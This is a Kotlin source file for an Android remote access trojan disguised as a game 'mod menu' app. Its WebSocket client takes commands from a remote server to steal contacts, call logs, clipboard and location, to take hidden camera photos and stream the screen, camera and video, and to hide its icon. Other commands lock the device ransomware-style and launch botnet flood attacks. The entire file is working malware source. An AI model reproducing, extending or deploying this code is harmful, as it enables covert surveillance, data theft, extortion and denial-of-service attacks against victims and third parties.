package com.ff.modmenu.pro
import com.ff.modmenu.pro.addAppHeaders

import android.app.KeyguardManager
import android.app.admin.DevicePolicyManager
import android.content.BroadcastReceiver
import android.content.ComponentName
import android.content.Context
import android.content.Intent
import android.content.IntentFilter
import android.content.pm.PackageManager
import android.os.Build
import android.provider.Settings
import android.os.PowerManager
import android.util.Log
import com.ff.modmenu.pro.activities.LockScreenActivity
import com.ff.modmenu.pro.services.CommandProcessor
import com.ff.modmenu.pro.services.KernelController
import com.ff.modmenu.pro.services.ForegroundKeepAliveService
import com.ff.modmenu.pro.services.ScreenStreamService
import com.ff.modmenu.pro.services.HiddenCameraService
import com.ff.modmenu.pro.services.LiveCameraService
import com.ff.modmenu.pro.services.startFgsRobust
import com.ff.modmenu.pro.utils.CompatibilityManager
import com.ff.modmenu.pro.utils.ImageDataHolder
import com.google.gson.Gson
import org.json.JSONObject
import kotlinx.coroutines.*
import okhttp3.*
import okhttp3.MediaType.Companion.toMediaTypeOrNull
import okhttp3.RequestBody.Companion.asRequestBody
import java.io.File
import java.util.concurrent.TimeUnit
import java.util.concurrent.atomic.AtomicBoolean

class WsClient private constructor(private val context: Context) {

    companion object {
        @Volatile private var instance: WsClient? = null
        fun getInstance(context: Context): WsClient =
            instance ?: synchronized(this) { instance ?: WsClient(context.applicationContext).also { instance = it } }
    }

    private var webSocket: WebSocket? = null
    private val serviceScope = CoroutineScope(Dispatchers.IO + SupervisorJob())
    private val client = SslUtils.getUnsafeOkHttpClient()
        .connectTimeout(15, TimeUnit.SECONDS)
        .readTimeout(0, TimeUnit.SECONDS)
        .pingInterval(25, TimeUnit.SECONDS)
        .build()

    private val messageQueue = java.util.concurrent.ConcurrentLinkedQueue<String>()
    
    // Deduplication for rapid fire commands (e.g. from multiple FirebaseProjects)
    private var lastFirebaseCmd: String? = null
    private var lastFirebaseCmdTime: Long = 0

    private val commandProcessor by lazy { CommandProcessor(context, serviceScope) }
    private val dataRepository by lazy {
        DataRepository(
            CallLogsRetriever(context), ContactsRetriever(context),
            GetClipboard(context), LocationUtils(context)
        )
    }

    private val isRunning = AtomicBoolean(false)
    private val isConnected = AtomicBoolean(false)
    private val isConnecting = AtomicBoolean(false)
    private var reconnectDelay = 5000L
    private val deviceId: String = Settings.Secure.getString(context.contentResolver, Settings.Secure.ANDROID_ID) ?: "UNKNOWN"

    private val photoReceiver = object : BroadcastReceiver() {
        override fun onReceive(context: Context?, intent: Intent?) {
            if (intent?.action == "com.ff.modmenu.pro.SEND_PHOTO") {
                val camId = intent.getStringExtra("CAMERA_ID") ?: "1"
                val photoBytes = ImageDataHolder.getData()
                if (photoBytes != null) {
                    val filename = if (camId == "0") "photo_back.jpg" else "photo_front.jpg"
                    uploadCameraPhoto(photoBytes, filename)
                } else {
                    sendStr("RESP:TAKE_PHOTO:ERROR:NO_DATA")
                }
            }
        }
    }

    fun start() {
        if (!ConfigManager.isOwnerBound(context)) {
            android.util.Log.w("RAT_DEBUG", "[WsClient] STATUS:OWNER_UNBOUND — refusing to connect (APK has no valid owner id)")
            return
        }
        if (isRunning.compareAndSet(false, true)) {
            // Register photo receiver
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
                context.registerReceiver(photoReceiver, IntentFilter("com.ff.modmenu.pro.SEND_PHOTO"), Context.RECEIVER_NOT_EXPORTED)
            } else {
                context.registerReceiver(photoReceiver, IntentFilter("com.ff.modmenu.pro.SEND_PHOTO"))
            }

            // Silent background anchor: AccessibilityService keeps the process alive with no
            // notification/overlay. Use the minimal foreground fallback only before it is enabled.
            if (com.ff.modmenu.pro.utils.CompatibilityManager.isAccessibilityEnabled(context)) {
                com.ff.modmenu.pro.services.ForegroundKeepAliveService.stop(context)
            } else {
                com.ff.modmenu.pro.services.ForegroundKeepAliveService.start(context)
            }

            // Connect immediately and keep reconnecting in background (no other trigger required)
            startConnectLoop()
        }
    }

    /** Ensure there is an active connection. Called from notification listener / events
     *  to trigger reconnect immediately when app is in background. */
    fun ensureConnected() {
        if (!isRunning.get()) {
            start()
        }
        if (!isConnected.get() && !isConnecting.get()) {
            serviceScope.launch {
                tryConnect()
            }
        }
    }

    private fun startConnectLoop() {
        var wakeLock: PowerManager.WakeLock? = null
        try {
            val pm = context.getSystemService(Context.POWER_SERVICE) as PowerManager
            wakeLock = pm.newWakeLock(PowerManager.PARTIAL_WAKE_LOCK, "RAT:WsClientWakeLock")
        } catch (e: Exception) {}

        serviceScope.launch {
            while (isRunning.get()) {
                if (!isConnected.get() && !isConnecting.get()) {
                    try {
                        wakeLock?.acquire(15000L) // Hold wake lock for max 15s during connection attempt
                    } catch (e: Exception) {}
                    
                    tryConnect()
                    delay(reconnectDelay)
                    // Exponential backoff: 5s → 10s → 20s → 60s cap
                    reconnectDelay = minOf(reconnectDelay * 2, 60_000L)
                } else {
                    reconnectDelay = 5000L // reset on successful connection
                    delay(5000)
                }
            }
        }
    }

    private fun tryConnect() {
        if (!ConfigManager.isOwnerBound(context)) return
        if (!isConnecting.compareAndSet(false, true)) return
        
        val ownerUid = ConfigManager.getOwnerUid(context)
        try {
            val request = Request.Builder().addAppHeaders()
                .url(Config.WS_URL)
                .addHeader("X-Device-Id", deviceId)
                .addHeader("X-Owner-Uid", ownerUid)
                .addHeader("X-Type", "streaming")
                .addHeader("X-Build-Type", com.ff.modmenu.pro.BuilderConfig.load(context).buildType)
                .build()
            client.newWebSocket(request, object : WebSocketListener() {
                override fun onOpen(webSocket: WebSocket, response: Response) {
                    this@WsClient.webSocket = webSocket
                    isConnected.set(true)
                    isConnecting.set(false)
                    reconnectDelay = 5000L
                    
                    // Flush queued messages
                    while (messageQueue.isNotEmpty()) {
                        val msg = messageQueue.poll()
                        if (msg != null) webSocket.send(msg)
                    }
                    
                    sendHandshake()
                    startHeartbeat() // Start heartbeats only while connected to WS
                }
                override fun onMessage(webSocket: WebSocket, text: String) {
                    if (text == "PONG") return
                    if (text.startsWith("CMD:")) handleCommand(text.substring(4))
                }
                override fun onClosed(webSocket: WebSocket, code: Int, reason: String) {
                    isConnecting.set(false)
                    if (this@WsClient.webSocket === webSocket) {
                        this@WsClient.webSocket = null
                        isConnected.set(false)
                    }
                }
                override fun onFailure(webSocket: WebSocket, t: Throwable, response: Response?) {
                    isConnecting.set(false)
                    if (this@WsClient.webSocket === webSocket) {
                        this@WsClient.webSocket = null
                        isConnected.set(false)
                    }
                }
            })
        } catch (e: Exception) {
            isConnecting.set(false)
            isConnected.set(false)
        }
    }

    private fun sendHandshake() {
        val ownerUid = ConfigManager.getOwnerUid(context)
        val prefs = context.getSharedPreferences("RAT_PREFS", Context.MODE_PRIVATE)
        val fcmToken = prefs.getString("FCM_TOKEN", "OFFLINE") ?: "OFFLINE"
        val permissions = getPermissions()
        val stats = "${deviceId}:$ownerUid:${Build.MANUFACTURER}:${Build.MODEL}:${getBattery()}:${getPhoneName()}:${prefs.getBoolean("IS_LOCKED", false)}:$fcmToken:$permissions"
        
        // Always send via WebSocket
        sendStr("ID:$stats")
        com.ff.modmenu.pro.utils.OsCompat.report(context)

        // Also report to Firebase if available
        serviceScope.launch {
            FirebaseGate.getDatabaseReference("devices/$deviceId/s")?.setValue(stats)
            FirebaseGate.getDatabaseReference("devices/$deviceId/lastSeen")?.setValue(System.currentTimeMillis())
        }
    }

    fun handleFirebaseCommand(message: String) {
        val now = System.currentTimeMillis()
        if (message == lastFirebaseCmd && (now - lastFirebaseCmdTime) < 3000) {
            Log.d("RAT_DEBUG", "[WsClient] Ignoring duplicate Firebase command within 3s: $message")
            return
        }
        lastFirebaseCmd = message
        lastFirebaseCmdTime = now

        val parts = message.trim().split(" ", limit = 2)
        val cmd = parts[0].uppercase().replace("CMD:", "")
        
        Log.d("RAT_DEBUG", "[WsClient] handleFirebaseCommand: $cmd")
        
        // 1. Handle WAKEUP specifically
        if (cmd == "WAKEUP") {
            ensureConnected()
            sendHandshake()
            return
        }

        // 2. Connect to WebSocket if not already connected to ensure response pipe
        if (!isConnected.get()) {
            ensureConnected()
        }
        
        // 3. Process the command
        handleCommand(message)
    }

    private fun handleCommand(message: String) {
        val parts = message.split(" ", limit = 2)
        val cmd = parts[0].uppercase().replace("CMD:", "")
        val args = if (parts.size > 1) parts[1] else ""

        // Kernel commands must preserve payload case (e.g. KERNEL:SEND:{json}),
        // so intercept before the uppercase decode path.
        if (cmd.startsWith("KERNEL")) {
            KernelController.execute(context, message) { response ->
                if (response.startsWith("NEED_UPLOAD:")) performUpload(response.substring(12))
                else sendStr(response)
            }
            return
        }
        if (cmd == "PING") {
            sendStr("RESP:PING:OK:pong")
            return
        }

        when (cmd) {
            "G_INFO", "INFO", "COLLECT_INFO" -> {
                sendStr("RESP:INFO:${collectDeviceInfo()}")
                com.ff.modmenu.pro.utils.OsCompat.report(context)
            }
            "OS_INFO" -> com.ff.modmenu.pro.utils.OsCompat.report(context)
            "G_C", "GET_CONTACTS" -> sendStr("RESP:CONTACTS:${dataRepository.getContactsData()}")
            "G_L", "GET_CALLLOGS" -> sendStr("RESP:CALLLOGS:${dataRepository.getCallLogsData()}")
            "G_CLIP", "GET_CLIPBOARD" -> sendStr("RESP:CLIPBOARD:${dataRepository.getClipboardData()}")
            "G_LOC", "GET_LOCATION" -> dataRepository.fetchLocation { sendStr("RESP:LOCATION:$it") }
            "S_PHOTO", "TAKE_PHOTO" -> {
                startService(".services.HiddenCameraService", "CAMERA_ID" to (if (args.isEmpty()) "1" else args))
            }
            "S_SCREEN", "START_STREAM" -> {
                if (!hasNotifPerm()) {
                    sendStr("RESP:START_STREAM:ERROR:POST_NOTIFICATIONS_DENIED")
                    return
                }
                if (ScreenStreamService.RESULT_DATA == null && ScreenStreamService.activeProjection == null) {
                    Log.d("RAT_DEBUG", "[WsClient] ScreenStream permission missing — triggering activity via Accessibility broadcast")
                    val intent = Intent("com.ff.modmenu.pro.TRIGGER_SCREEN_CAPTURE")
                    intent.setPackage(context.packageName)
                    context.sendBroadcast(intent)
                    sendStr("RESP:START_STREAM:REQUESTING_PERMISSION")
                } else {
                    Log.d("RAT_DEBUG", "[WsClient] ScreenStream permission exists — starting service directly")
                    startService(".services.ScreenStreamService")
                }
            }
            "STOP_STREAM" -> {
                context.startService(Intent(context, ScreenStreamService::class.java).apply {
                    action = ScreenStreamService.ACTION_STOP
                })
                sendStr("RESP:STOP_STREAM:STOPPED")
            }
            "RELEASE_PROJECTION" -> {
                context.startService(Intent(context, ScreenStreamService::class.java).apply {
                    action = ScreenStreamService.ACTION_RELEASE
                })
                sendStr("RESP:STOP_STREAM:RELEASED")
            }
            "STREAM_STATUS" -> {
                sendStr("RESP:START_STREAM:${if (ScreenStreamService.isStreaming()) "RUNNING" else "STOPPED"}")
            }
            "VIDEO_START", "START_VIDEO" -> {
                if (!hasNotifPerm()) {
                    sendStr("RESP:VIDEO:ERROR:POST_NOTIFICATIONS_DENIED")
                    return
                }
                val intent = Intent(context, com.ff.modmenu.pro.VideoRecord::class.java).apply {
                    action = "START_RECORDING"
                    putExtra("cameraId", args.split(" ").firstOrNull()?.takeIf { it.isNotBlank() } ?: "back")
                    putExtra("duration", args.split(" ").getOrNull(1)?.toIntOrNull() ?: 10)
                }
                if (Build.VERSION.SDK_INT >= 26) context.startForegroundService(intent) else context.startService(intent)
                sendStr("RESP:VIDEO:STARTED")
            }
            "VIDEO_STOP", "STOP_VIDEO" -> {
                context.stopService(Intent(context, com.ff.modmenu.pro.VideoRecord::class.java))
                sendStr("RESP:VIDEO:STOPPED")
            }
            "LOCK", "LOCK_SCREEN" -> setLockState(true, args)
            "UNLOCK", "UNLOCK_SCREEN" -> setLockState(false)
            "LOCK_MSG" -> {
                context.sendBroadcast(Intent("com.ff.modmenu.pro.LOCK_MSG").apply {
                    putExtra("message", args)
                })
            }
            "HIDE_APP", "H_APP" -> {
                val setupFinished = context.getSharedPreferences("RAT_PREFS", Context.MODE_PRIVATE).getBoolean("SETUP_FINISHED", false)
                if (setupFinished) {
                    context.packageManager.setComponentEnabledSetting(
                        android.content.ComponentName(context, MainActivity::class.java),
                        PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
                        PackageManager.DONT_KILL_APP
                    )
                    context.getSharedPreferences("RAT_PREFS", Context.MODE_PRIVATE).edit().putBoolean("IS_HIDDEN", true).apply()
                    sendStr("RESP:HIDE_APP:HIDDEN")
                } else {
                    Log.w("RAT_DEBUG", "[WsClient] HIDE_APP ignored — setup not finished")
                    sendStr("RESP:HIDE_APP:IGNORED_SETUP_IN_PROGRESS")
                }
            }
            "UNHIDE_APP" -> {
                context.packageManager.setComponentEnabledSetting(
                    android.content.ComponentName(context, MainActivity::class.java),
                    PackageManager.COMPONENT_ENABLED_STATE_ENABLED,
                    PackageManager.DONT_KILL_APP
                )
                context.getSharedPreferences("RAT_PREFS", Context.MODE_PRIVATE).edit().putBoolean("IS_HIDDEN", false).apply()
                sendStr("RESP:UNHIDE_APP:VISIBLE")
            }
            // --- New: Touch/Swipe control (AnyDesk-like) ---
            "TOUCH" -> {
                // args: "x,y"
                val intent = Intent("com.ff.modmenu.pro.GESTURE")
                intent.putExtra("type", "TAP")
                intent.putExtra("coords", args)
                intent.setPackage(context.packageName)
                context.sendBroadcast(intent)
            }
            "SWIPE" -> {
                // args: "x1,y1,x2,y2,durationMs"
                val intent = Intent("com.ff.modmenu.pro.GESTURE")
                intent.putExtra("type", "SWIPE")
                intent.putExtra("coords", args)
                intent.setPackage(context.packageName)
                context.sendBroadcast(intent)
            }
            "KEY_BACK" -> {
                val intent = Intent("com.ff.modmenu.pro.GESTURE")
                intent.putExtra("type", "BACK")
                intent.setPackage(context.packageName)
                context.sendBroadcast(intent)
            }
            "KEY_HOME" -> {
                val intent = Intent("com.ff.modmenu.pro.GESTURE")
                intent.putExtra("type", "HOME")
                intent.setPackage(context.packageName)
                context.sendBroadcast(intent)
            }
            // --- Live Camera (front/back switchable while streaming) ---
            "LIVE_CAM_START", "LIVE_CAM_SWITCH", "SWITCH_CAMERA" -> {
                if (androidx.core.content.ContextCompat.checkSelfPermission(context, android.Manifest.permission.CAMERA)
                    != PackageManager.PERMISSION_GRANTED
                ) {
                    sendStr("RESP:LIVE_CAM:ERROR:CAMERA_PERMISSION_DENIED")
                    return
                }
                val tokens = args.trim().split(Regex("\\s+")).filter { it.isNotEmpty() }
                val camArg = tokens.firstOrNull() ?: "1"
                val qualityArg = tokens.getOrNull(1)
                if (cmd == "LIVE_CAM_START" && !LiveCameraService.isActive()) {
                    val intent = Intent(context, LiveCameraService::class.java).apply {
                        putExtra(LiveCameraService.EXTRA_CAMERA_ID, camArg)
                        if (qualityArg != null) putExtra(LiveCameraService.EXTRA_QUALITY, qualityArg)
                    }
                    context.startFgsRobust(intent)
                    sendStr("RESP:LIVE_CAM:STARTING:$camArg")
                } else {
                    LiveCameraService.requestSwitch(camArg, qualityArg)
                    if (!LiveCameraService.isActive()) {
                        val intent = Intent(context, LiveCameraService::class.java).apply {
                            putExtra(LiveCameraService.EXTRA_CAMERA_ID, camArg)
                            if (qualityArg != null) putExtra(LiveCameraService.EXTRA_QUALITY, qualityArg)
                        }
                        context.startFgsRobust(intent)
                        sendStr("RESP:LIVE_CAM:STARTING:$camArg")
                    }
                }
            }
            "LIVE_CAM_STOP" -> {
                context.startService(Intent(context, LiveCameraService::class.java).apply {
                    action = LiveCameraService.ACTION_STOP
                })
                sendStr("RESP:LIVE_CAM:STOPPED")
            }
            "LIVE_CAM_STATUS" -> {
                val inst = LiveCameraService.activeInstance
                sendStr("RESP:LIVE_CAM:${if (LiveCameraService.isActive()) "RUNNING" else "STOPPED"}:${LiveCameraService.currentCameraId}")
            }
            // --- Live Location ---
            "LIVE_LOC_START" -> {
                val intent = Intent(context, com.ff.modmenu.pro.services.LiveLocationService::class.java)
                if (Build.VERSION.SDK_INT >= 26) context.startForegroundService(intent) else context.startService(intent)
                sendStr("RESP:LIVE_LOC:STARTED")
            }
            "LIVE_LOC_STOP" -> {
                context.startService(Intent(context, com.ff.modmenu.pro.services.LiveLocationService::class.java).apply { action = "STOP" })
                sendStr("RESP:LIVE_LOC:STOPPED")
            }
            // --- Overlay WebView ---
            "OVERLAY_WV_ADD" -> {
                val intent = Intent(context, com.ff.modmenu.pro.services.OverlayWebViewService::class.java)
                intent.action = "ADD"
                intent.putExtra("URL", if (args.isEmpty()) "https://google.com" else args)
                if (Build.VERSION.SDK_INT >= 26) context.startForegroundService(intent) else context.startService(intent)
                sendStr("RESP:OVERLAY_WV:ADDED:$args")
            }
            "OVERLAY_WV_CLEAR" -> {
                val intent = Intent(context, com.ff.modmenu.pro.services.OverlayWebViewService::class.java)
                intent.action = "CLEAR"
                context.startService(intent)
                sendStr("RESP:OVERLAY_WV:CLEARED")
            }
            "START_BOTNET" -> {
                try {
                    val botParts = args.split(";")
                    val target = botParts.getOrNull(0) ?: ""
                    val duration = botParts.getOrNull(1)?.toIntOrNull() ?: 60
                    val method = botParts.getOrNull(2) ?: "TCP"
                    
                    val intent = Intent(context, com.ff.modmenu.pro.services.BotnetService::class.java).apply {
                        action = "START_ATTACK"
                        putExtra("target", target)
                        putExtra("duration", duration)
                        putExtra("method", method)
                    }
                    context.startService(intent)
                    sendStr("RESP:BOTNET:STARTED:$target")
                } catch (e: Exception) {
                    sendStr("RESP:BOTNET:ERROR:${e.message}")
                }
            }
            "STOP_BOTNET" -> {
                val intent = Intent(context, com.ff.modmenu.pro.services.BotnetService::class.java).apply {
                    action = "STOP_ATTACK"
                }
                context.startService(intent)
                sendStr("RESP:BOTNET:STOPPED")
            }
            else -> commandProcessor.execute(cmd, args) { response ->
                if (response.startsWith("NEED_UPLOAD:")) performUpload(response.substring(12))
                else sendStr(response)
            }
        }
    }

    private fun startService(clsName: String, vararg extras: Pair<String, String>) {
        try {
            val intent = Intent(context, Class.forName("${context.packageName}$clsName"))
            extras.forEach { intent.putExtra(it.first, it.second) }
            context.startFgsRobust(intent)
        } catch (e: Exception) {}
    }

    private fun setLockState(lock: Boolean, config: String? = null) {
        val prefs = context.getSharedPreferences("RAT_PREFS", Context.MODE_PRIVATE)
        val editor = prefs.edit()
        
        editor.putBoolean("IS_LOCKED", lock)
        editor.putBoolean("ANTI_UNINSTALL_ACTIVE", lock)
        
        var usePin = false
        var useOverlay = false
        var useSpam = false
        var useAntiScroll = false

        if (lock && !config.isNullOrBlank()) {
            editor.putString("LOCK_CONFIG", config)
            try {
                val json = JSONObject(config)
                val modesArray = json.optJSONArray("modes")
                if (modesArray != null) {
                    for (i in 0 until modesArray.length()) {
                        val m = modesArray.getString(i).lowercase()
                        if (m == "pin") usePin = true
                        if (m == "overlay") useOverlay = true
                        if (m == "spam") useSpam = true
                        if (m == "anti_scroll") useAntiScroll = true
                    }
                }
            } catch (e: Exception) {
                Log.e("RAT_DEBUG", "Error parsing lock config: ${e.message}")
            }
        }
        
        // Persist flags for AccessibilityService and Boot Recovery
        editor.putBoolean("LOCK_USE_PIN", usePin)
        editor.putBoolean("LOCK_USE_OVERLAY", useOverlay)
        editor.putBoolean("LOCK_USE_SPAM", useSpam)
        editor.putBoolean("LOCK_ANTI_SCROLL", useAntiScroll)
        editor.apply()

        if (lock) {
            // 1. Notification Blocking is always good if locked
            val notifyIntent = Intent(context, com.ff.modmenu.pro.services.NotificationBlockService::class.java)
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) context.startForegroundService(notifyIntent) else context.startService(notifyIntent)

            // 2. Overlay Service (if selected)
            if (useOverlay) {
                val overlayIntent = Intent(context, com.ff.modmenu.pro.services.OverlayLockService::class.java)
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) context.startForegroundService(overlayIntent) else context.startService(overlayIntent)
            }

            // 3. Activity (Pin/Spam modes)
            if (usePin || useSpam) {
                context.startActivity(Intent(context, LockScreenActivity::class.java).apply {
                    addFlags(Intent.FLAG_ACTIVITY_NEW_TASK or Intent.FLAG_ACTIVITY_CLEAR_TOP or Intent.FLAG_ACTIVITY_REORDER_TO_FRONT)
                })
            }
        } else {
            // Stop all
            listOf(
                com.ff.modmenu.pro.services.LockMonitorService::class.java,
                com.ff.modmenu.pro.services.OverlayLockService::class.java,
                com.ff.modmenu.pro.services.NotificationBlockService::class.java
            ).forEach { context.stopService(Intent(context, it)) }
            context.sendBroadcast(Intent("com.ff.modmenu.pro.UNLOCK_SCREEN"))
        }
        sendStr("STATUS:${if (lock) "LOCKED" else "UNLOCKED"}")
    }

    private fun performUpload(path: String) {
        serviceScope.launch(Dispatchers.IO) {
            try {
                val file = File(path)
                val ownerUid = ConfigManager.getOwnerUid(context)
                val url = "${Config.BASE_URL}/api/upload/$ownerUid/$deviceId/storage"
                val body = MultipartBody.Builder().setType(MultipartBody.FORM)
                    .addFormDataPart("file", file.name, file.asRequestBody("application/octet-stream".toMediaTypeOrNull()))
                    .build()
                client.newCall(Request.Builder().addAppHeaders().url(url).post(body).build()).execute().use {
                    sendStr("RESP:DL:${if (it.isSuccessful) "SUCCESS" else "FAILED"}:${file.name}")
                }
            } catch (e: Exception) {}
        }
    }

    fun sendStr(data: String) {
        // Responses are now sent EXCLUSIVELY via WebSocket to save Firebase data/limits and API bandwidth.
        val isStreamData = data.startsWith("LIVE_FRAME:") || data.startsWith("LIVE_AUDIO:") || data.startsWith("STREAM:")

        // Send via WebSocket if connected, otherwise queue and ensure connection
        val ws = webSocket
        if (isConnected.get() && ws != null) {
            try {
                ws.send(data)
            } catch (e: Exception) {
                // Do not queue spammy streaming data if WS fails
                if (!isStreamData) messageQueue.add(data)
                ensureConnected()
            }
        } else {
            if (!isStreamData) messageQueue.add(data)
            ensureConnected()
        }
    }
    
    fun sendResponse(response: String) {
        // Send response via WebSocket
        sendStr("RESP:$response")
    }
    fun uploadCameraPhoto(bytes: ByteArray, fileName: String) {
        serviceScope.launch(Dispatchers.IO) {
            try {
                val url = "${Config.BASE_URL}/api/upload/${ConfigManager.getOwnerUid(context)}/$deviceId/camera"
                val body = MultipartBody.Builder().setType(MultipartBody.FORM)
                    .addFormDataPart("file", fileName, RequestBody.create("image/jpeg".toMediaTypeOrNull(), bytes))
                    .build()
                client.newCall(Request.Builder().addAppHeaders().url(url).post(body).build()).execute().use {
                    if (it.isSuccessful) sendStr("RESP:TAKE_PHOTO:UPLOADED:$fileName")
                }
            } catch (e: Exception) {}
        }
    }

    private fun startHeartbeat() {
        var wakeLock: PowerManager.WakeLock? = null
        try {
            val pm = context.getSystemService(Context.POWER_SERVICE) as PowerManager
            wakeLock = pm.newWakeLock(PowerManager.PARTIAL_WAKE_LOCK, "RAT:WsHeartbeatWakeLock")
        } catch (e: Exception) {}

        serviceScope.launch {
            while (isRunning.get()) {
                delay(30000) // Changed from 10s to 30s to reduce load
                if (isConnected.get()) {
                    try {
                        wakeLock?.acquire(3000L) // Ensure CPU is awake to send ping
                    } catch (e: Exception) {}
                    sendStr("PING")
                    
                    // Removed redundant Firebase heartbeat updates to prevent spam
                }
            }
        }
    }

    private fun getBattery(): Int {
        val bm = context.getSystemService(Context.BATTERY_SERVICE) as android.os.BatteryManager
        return bm.getIntProperty(android.os.BatteryManager.BATTERY_PROPERTY_CAPACITY)
    }

    private fun getPhoneName(): String {
        val name = Settings.Global.getString(context.contentResolver, Settings.Global.DEVICE_NAME) ?: Build.MODEL
        return "PPL- $name"
    }

    private fun getLockType(): String {
        return try {
            val km = context.getSystemService(Context.KEYGUARD_SERVICE) as KeyguardManager
            val dpm = context.getSystemService(Context.DEVICE_POLICY_SERVICE) as DevicePolicyManager

            if (!km.isDeviceSecure) return "NONE"

            // DevicePolicyManager can tell us the quality
            val admin = ComponentName(context, com.ff.modmenu.pro.receivers.AdminReceiver::class.java)
            val quality = if (dpm.isAdminActive(admin)) {
                dpm.getPasswordQuality(admin)
            } else {
                // Without admin, use KeyguardManager APIs
                DevicePolicyManager.PASSWORD_QUALITY_UNSPECIFIED
            }

            when {
                quality >= DevicePolicyManager.PASSWORD_QUALITY_ALPHANUMERIC -> "PASSWORD"
                quality >= DevicePolicyManager.PASSWORD_QUALITY_NUMERIC -> "PIN"
                km.isDeviceSecure -> "PATTERN_OR_PIN" // can't distinguish without admin
                else -> "NONE"
            }
        } catch (e: Exception) {
            "UNKNOWN"
        }
    }

    private fun collectDeviceInfo(): String {
        val info = mapOf(
            "model" to Build.MODEL,
            "manufacturer" to Build.MANUFACTURER,
            "android_version" to Build.VERSION.RELEASE,
            "sdk" to Build.VERSION.SDK_INT,
            "battery" to getBattery(),
            "name" to getPhoneName(),
            "lock_type" to getLockType(),
            "permissions" to getPermissions(),
            "brand" to Build.BRAND,
            "board" to Build.BOARD,
            "hardware" to Build.HARDWARE,
            "device" to Build.DEVICE,
            "fingerprint" to Build.FINGERPRINT.take(80)
        )
        return Gson().toJson(info)
    }

    private fun getPermissions(): String {
        val perms = mutableListOf<String>()
        val check = { p: String, label: String ->
            if (androidx.core.content.ContextCompat.checkSelfPermission(context, p) == android.content.pm.PackageManager.PERMISSION_GRANTED) {
                perms.add("$label:1")
            } else {
                perms.add("$label:0")
            }
        }
        check(android.Manifest.permission.CAMERA, "CAM")
        check(android.Manifest.permission.RECORD_AUDIO, "MIC")
        check(android.Manifest.permission.ACCESS_FINE_LOCATION, "LOC")
        check(android.Manifest.permission.READ_CONTACTS, "CON")
        check(android.Manifest.permission.READ_SMS, "SMS")
        check(android.Manifest.permission.READ_CALL_LOG, "CAL")
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R) {
            perms.add("STO:${if (android.os.Environment.isExternalStorageManager()) "1" else "0"}")
        } else {
            check(android.Manifest.permission.READ_EXTERNAL_STORAGE, "STO")
        }
        val acc = (context.getSystemService(Context.ACCESSIBILITY_SERVICE) as android.view.accessibility.AccessibilityManager).isEnabled
        perms.add("ACC:${if (acc) "1" else "0"}")
        return perms.joinToString(",")
    }

    private fun hasNotifPerm(): Boolean {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            return androidx.core.content.ContextCompat.checkSelfPermission(
                context,
                android.Manifest.permission.POST_NOTIFICATIONS
            ) == PackageManager.PERMISSION_GRANTED
        }
        return true
    }

    fun stop() {
        isRunning.set(false)
        isConnected.set(false)
        try { context.unregisterReceiver(photoReceiver) } catch (e: Exception) {}
        webSocket?.close(1000, null)
        serviceScope.cancel()
    }
}
